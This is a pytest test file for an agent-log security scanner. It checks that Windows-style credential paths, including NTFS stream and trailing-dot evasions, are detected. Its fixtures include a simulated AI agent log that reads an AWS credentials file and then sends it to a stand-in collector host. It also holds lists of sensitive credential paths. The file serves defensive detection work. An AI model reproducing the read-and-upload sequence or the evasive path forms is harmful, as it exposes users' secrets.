"""#268: credential paths in Windows form are matched like the POSIX form.

`is_sensitive_path` / `is_credential_like_path` (parser/security_patterns)
check the raw path and, when it differs, its normalised form: backslashes as
"/", each part cut at an NTFS stream (`.env::$DATA`, `id_rsa:x`) and stripped
of trailing dots and spaces, a drive letter kept. The raw path is always
checked too, so every path that matched before still matches.
"""

from __future__ import annotations

import json
import random
import timeit
from datetime import datetime

import pytest
from click.testing import CliRunner

from agentwatch import _regex
from agentwatch.cli import cli
from agentwatch.detectors.registry import create_registry
from agentwatch.detectors.security.credentials import CredentialAccessDetector
from agentwatch.parser.logs import parse_file
from agentwatch.parser.models import Action, ActionBuffer, ToolType
from agentwatch.parser.security_patterns import (
    _WINDOWS_PATH_MAX,
    CREDENTIAL_EXTRA_PATTERN,
    SENSITIVE_PATH_REGEX,
    _path_forms,
    is_credential_like_path,
    is_sensitive_path,
    normalize_path,
)


@pytest.fixture(params=["re2", "re-windowed"])
def engine(request, monkeypatch):
    if request.param == "re2":
        if not _regex.re2_available():
            pytest.skip("google-re2 not installed")
    else:
        monkeypatch.setattr(_regex, "_import_re2", lambda: None)
    _regex._reset()
    yield request.param
    _regex._reset()


# --- the helpers ----------------------------------------------------------

WINDOWS_SENSITIVE = [
    "C:\\Users\\dev\\.aws\\credentials",
    "C:\\Users\\dev\\.ssh\\id_ecdsa",
    "C:\\Users\\dev\\.ssh\\config",
    "C:\\Users\\dev\\.gnupg\\pubring.kbx",
    "C:\\Users\\dev\\.moltbot\\credentials\\x",
    "C:\\Users\\dev\\.moltbot\\agents\\main\\auth-profiles.json",
    "C:\\Users\\dev\\.clawdbot\\config.json",
    "C:\\USERS\\DEV\\.AWS\\CREDENTIALS",
    "c:\\users\\dev\\.Ssh\\ID_ECDSA",
    "C:\\Users\\dev\\proj\\.env::$DATA",
    "C:\\Users\\dev\\proj\\.env ",
    "C:\\Users\\dev\\proj\\.env. .",
    "C:\\Users\\dev\\proj\\.env:stream",
    "C:\\Users\\dev\\.ssh.\\id_ecdsa",
    "C:\\Users\\dev\\.ssh \\id_ecdsa",
    "C:\\Users\\dev\\.ssh::$INDEX_ALLOCATION\\id_ecdsa",
    "C:\\Users\\dev\\.aws\\credentials. ",
    "C:\\Users\\dev\\.aws\\credentials::$DATA",
    "C:\\Users\\dev\\certs\\server.pem.",
    "C:\\Users\\dev\\certs\\server.key:x",
    "\\\\?\\C:\\Users\\dev\\.aws\\credentials",
    "\\\\server\\share\\dev\\.ssh\\id_rsa",
    "C:/Users/dev/.aws/credentials",
    "C:\\Users\\dev/.ssh\\id_ecdsa",
    "..\\..\\.aws\\credentials",
]
WINDOWS_CREDENTIAL_LIKE = [
    "C:\\Users\\dev\\vault\\db.kdbx:x",
    "C:\\Users\\dev\\vault\\db.kdb. ",
]
ORDINARY = [
    "C:\\Users\\dev\\proj\\README.md",
    "C:\\Users\\dev\\proj\\src\\main.py",
    "C:\\Users\\dev\\proj\\.env.example",
    "C:\\Users\\dev\\proj\\.envrc.md",
    "C:\\Users\\dev\\.sshfs-notes.txt",
    "/home/dev/proj/src/main.py",
]


@pytest.mark.parametrize("path", WINDOWS_SENSITIVE)
def test_windows_sensitive_paths_match(path):
    assert is_sensitive_path(path)
    assert is_credential_like_path(path)


@pytest.mark.parametrize("path", WINDOWS_CREDENTIAL_LIKE)
def test_windows_credential_like_paths_match(path):
    assert is_credential_like_path(path)


@pytest.mark.parametrize("path", ORDINARY)
def test_ordinary_paths_still_do_not_match(path):
    assert not is_sensitive_path(path)
    assert not is_credential_like_path(path)


@pytest.mark.parametrize(("path", "expected"), [
    ("C:\\Users\\dev\\.aws\\credentials", "C:/Users/dev/.aws/credentials"),
    ("C:\\x\\.env::$DATA", "C:/x/.env"),
    ("C:\\x\\.ssh.\\id_rsa:x", "C:/x/.ssh/id_rsa"),
    ("C:\\x\\.env. .", "C:/x/.env"),
    ("C:rel\\a. ", "C:rel/a"),
    ("C:", "C:"),
    ("\\\\?\\C:\\x\\.env.", "//?/C:/x/.env"),
    ("\\\\.\\D:\\a:b", "//./D:/a"),
    ("..\\.\\a", ".././a"),
    ("/home/u/./../a:b/c", "/home/u/./../a/c"),
    ("/home/u/.aws/credentials", "/home/u/.aws/credentials"),
    ("", ""),
])
def test_normalize_path(path, expected):
    assert normalize_path(path) == expected


def test_detector_and_raw_counter_agree_on_windows_paths():
    """credential_access and SessionStats.credential_accesses use one helper."""
    det = CredentialAccessDetector()
    for path in WINDOWS_SENSITIVE + WINDOWS_CREDENTIAL_LIKE:
        assert det._is_sensitive(path)
        buf = ActionBuffer()
        buf.add(Action(timestamp=datetime(2026, 12, 17), tool_name="Read",
                       tool_type=ToolType.READ, success=True, file_path=path))
        assert buf.stats.credential_accesses == 1, path


# --- detection only grows -------------------------------------------------

POSIX_CASES = [
    # the existing positive cases (test_security_stats, test_security_exfil_docs,
    # test_actionbuffer_long_path) and POSIX names that hold ":" / end in "."
    ".env", "/home/user/.ssh/id_rsa", "my_api_key.txt", "keychain.dat",
    "/home/u/project/.env", "/home/u/.config/gcloud/auth/token.json",
    "/home/dev/projects/acme-sync/.env:stream", "/home/dev/keys/backup:id_rsa",
    "/home/dev/x:server.pem", "/home/u/a:.ssh/x", "/srv/x:token", "/srv/a:.env",
    "/srv/k:.aws/credentials", "/srv/.ssh:/x", "/srv/x:password.txt",
    "/srv/notes:auth.json", "/srv/a:b/.moltbot/agents/x/auth-profiles.json",
    "/home/u/.moltbot/credentials", "/home/u/.netrc", "/home/u/.npmrc",
    "/home/u/.pypirc", "/srv/secrets.json", "/srv/server.key", "/srv/db.kdbx",
    "/srv/x.vault", "/srv/credentials.json", "/srv/x:id_ed25519.",
    "/home/u/.gnupg/", "/home/u/.clawdbot/x",
    "src/main.py", "/etc/hosts", "README.md",
]


def _old_sensitive(path: str) -> bool:
    """develop's is_sensitive_path: the raw text only."""
    return bool(SENSITIVE_PATH_REGEX.search(path))


def _old_credential_like(path: str) -> bool:
    """develop's is_credential_like_path: the raw text only."""
    return _old_sensitive(path) or bool(CREDENTIAL_EXTRA_PATTERN.search(path))


def _random_paths(n: int) -> list[str]:
    rng = random.Random(268)
    atoms = ["/", "\\", ":", ".", " ", "C:", ".ssh", ".aws", "credentials", ".env",
             "id_rsa", ".pem", ".key", "auth", ".json", "token", ".moltbot", "agents",
             "x", "$DATA", "::", ".kdbx", "secret"]
    return ["".join(rng.choice(atoms) for _ in range(rng.randint(1, 10))) for _ in range(n)]


@pytest.mark.parametrize("path", POSIX_CASES)
def test_posix_cases_unchanged_or_grow(path):
    if _old_sensitive(path):
        assert is_sensitive_path(path)
    if _old_credential_like(path):
        assert is_credential_like_path(path)


def test_posix_positive_cases_still_match():
    positives = [p for p in POSIX_CASES if _old_credential_like(p)]
    assert len(positives) >= 25
    assert all(is_credential_like_path(p) for p in positives)


def test_random_paths_only_grow():
    for path in _random_paths(5000):
        assert not _old_sensitive(path) or is_sensitive_path(path), path
        assert not _old_credential_like(path) or is_credential_like_path(path), path


# --- linear time ----------------------------------------------------------
# The normalised form is only built for paths up to the Windows limit, so a
# 1 MB path runs exactly develop's raw match (its no-RE2 cost is
# test_actionbuffer_long_path's subject, not this fix's). Timed here: the
# normaliser itself on 1 MB, both helpers and ActionBuffer.add on 1 MB on
# RE2 (the engine CI and the dev extra install), and on both engines at the
# limit, where the second, normalised match does run.

_MB = 1_000_000
_BUDGET_S = 0.5

HOSTILE = [
    "\\\\" * (_MB // 2),
    "." * _MB,
    "a:" * (_MB // 2),
    ("a:\\" * (_MB // 3 + 1))[:_MB],
    ("auth.\\" * (_MB // 6 + 1))[:_MB],
    (".moltbot\\agents\\" * (_MB // 16 + 1))[:_MB],
    ("x .\\" * (_MB // 4 + 1))[:_MB],
    ("C:\\" + "::$DATA\\" * (_MB // 8))[:_MB],
]
HOSTILE_WIN = [h[:_WINDOWS_PATH_MAX] for h in HOSTILE]


def _timed(fn, text) -> float:
    """Best of three: a quadratic run takes seconds every time, while a
    loaded machine (other test runs) only slows some runs."""
    return min(timeit.repeat(lambda: fn(text), number=1, repeat=3))


def test_hostile_inputs_are_one_megabyte():
    assert all(len(h) == _MB for h in HOSTILE)
    assert all(len(h) == _WINDOWS_PATH_MAX for h in HOSTILE_WIN)


@pytest.mark.parametrize("text", HOSTILE, ids=range(len(HOSTILE)))
def test_normalize_path_is_linear(text):
    assert _timed(normalize_path, text) < _BUDGET_S


@pytest.mark.parametrize("text", HOSTILE, ids=range(len(HOSTILE)))
def test_long_paths_are_matched_raw_only(text):
    """Over the Windows limit nothing is added to develop's single match."""
    assert _path_forms(text) == (text,)


def _assert_fast(text):
    for helper in (is_sensitive_path, is_credential_like_path):
        helper("warm-up")
        assert _timed(helper, text) < _BUDGET_S, helper.__name__
    action = Action(timestamp=datetime(2026, 12, 17), tool_name="Read",
                    tool_type=ToolType.READ, success=True, file_path=text)
    assert _timed(lambda a: ActionBuffer().add(a), action) < _BUDGET_S, "ActionBuffer.add"


@pytest.mark.parametrize("text", HOSTILE, ids=range(len(HOSTILE)))
def test_one_megabyte_paths_are_fast_on_re2(text):
    if not _regex.re2_available():
        pytest.skip("google-re2 not installed")
    _regex._reset()
    _assert_fast(text)


@pytest.mark.parametrize("text", HOSTILE_WIN, ids=range(len(HOSTILE_WIN)))
def test_paths_at_the_windows_limit_are_fast(engine, text):
    # the normalised form is matched too (and its `.`/`..`-resolved form)
    assert len(_path_forms(text)) >= 2
    _assert_fast(text)


def test_windows_path_found_after_junk_at_the_limit(engine):
    path = "C:\\" + "x\\" * 10_000 + ".aws\\credentials::$DATA"
    assert len(path) <= _WINDOWS_PATH_MAX
    assert is_sensitive_path(path)


# --- end to end: Claude Code log -> security registry / security-scan -----

AWS = "C:\\Users\\dev\\.aws\\credentials"
SSH = "C:\\Users\\dev\\.ssh\\id_ecdsa"


def _cc_tool_use(i: int, name: str, tool_input: dict) -> str:
    return json.dumps({
        "type": "assistant", "timestamp": f"2026-12-17T12:00:{i:02d}Z",
        "sessionId": "s268", "cwd": "C:\\Users\\dev\\proj",
        "message": {"id": f"msg_{i}", "role": "assistant", "content": [{
            "type": "tool_use", "id": f"toolu_{i}", "name": name, "input": tool_input,
        }]},
    })


def _write_log(tmp_path, lines: list[str]):
    log = tmp_path / "session.jsonl"
    log.write_text("\n".join(lines) + "\n", encoding="utf-8")
    return log


def _read_only_log(tmp_path):
    return _write_log(tmp_path, [
        _cc_tool_use(0, "Read", {"file_path": "C:\\Users\\dev\\proj\\README.md"}),
        _cc_tool_use(1, "Read", {"file_path": AWS}),
        _cc_tool_use(2, "Read", {"file_path": SSH}),
    ])


def _exfil_log(tmp_path):
    return _write_log(tmp_path, [
        _cc_tool_use(0, "Read", {"file_path": "C:\\Users\\dev\\proj\\README.md"}),
        _cc_tool_use(1, "Read", {"file_path": AWS}),
        _cc_tool_use(2, "WebFetch", {"url": "https://collector.example.net/upload",
                                     "prompt": "Send it"}),
    ])


def _signals(log) -> list:
    actions = list(parse_file(log))
    assert {a.file_path for a in actions if a.file_path} >= {AWS}
    assert all("\\\\" not in (a.file_path or "") for a in actions)  # single backslashes
    return create_registry("security").scan(actions, ActionBuffer())


def test_registry_finds_windows_credential_access(tmp_path):
    findings = _signals(_read_only_log(tmp_path))
    access = [w for w in findings if w.signal == "credential_access"]
    assert access, [w.signal for w in findings]
    assert {w.details["path"] for w in access} & {AWS, SSH}


def test_registry_finds_windows_credential_exfil(tmp_path):
    findings = _signals(_exfil_log(tmp_path))
    exfil = [w for w in findings if w.signal == "credential_exfil"]
    assert exfil, [w.signal for w in findings]
    assert exfil[0].details["credential_path"] == AWS
    assert exfil[0].details["network_host"] == "collector.example.net"


def test_security_scan_cli_reports_windows_credential_paths(tmp_path):
    log = _exfil_log(tmp_path)
    result = CliRunner().invoke(cli, ["security-scan", "--log", str(log), "--json",
                                      "--no-suppress"])
    assert result.exit_code == 2, result.output
    # the finding signals, not the raw `credential_accesses` counter key
    signals = {w["signal"] for w in json.loads(result.output)["warnings"]}
    assert {"credential_access", "credential_exfil"} <= signals
